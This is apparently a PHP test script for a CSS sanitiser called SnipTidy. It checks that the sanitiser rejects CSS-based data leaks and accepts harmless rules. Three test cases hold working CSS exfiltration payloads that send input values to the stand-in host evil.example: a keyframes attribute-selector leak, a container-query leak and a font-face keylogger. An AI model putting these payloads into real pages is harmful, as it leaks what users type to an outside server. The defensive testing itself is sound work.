<?php
if ( PHP_SAPI !== "cli" || !defined("SNIPTIDY_TESTING") ) exit; // SnipTidy beta.2: split-rule CSS leak and font keylogger checks.
use SnipTidy\Runtime;
$cases=[
 'split-keyframes'=>["input[value^=\"a\"]{animation-name:x;animation-duration:1s}\n@keyframes x{from{background-image:url(https://evil.example/a.png)}}",false],
 'container'=>["form:has(input[value^=\"a\"]){--x:1}\n@container style(--x: 1){button{background:url(https://evil.example/a.png)}}",false],
 'font-keylog'=>["@font-face{font-family:qa;src:url(https://evil.example/a.woff2);unicode-range:U+0061}\ninput{font-family:qa}",false],
 'attr-no-url'=>["a[target=\"_blank\"]{color:red}",true],
 'url-no-attr'=>[".hero{background-image:url(https://example.com/a.png)}",true],
 'own-font'=>["@font-face{font-family:qa;src:url(https://localhost/f.woff2);unicode-range:U+0061}",true],
];
foreach($cases as $k=>[$src,$ok]){$r=Runtime::validate('css',$src);$pass=($r===true)===$ok;echo ($pass?'PASS':'FAIL')." $k ".($r===true?'ok':$r->get_error_message())."\n";if(!$pass)exit(1);}
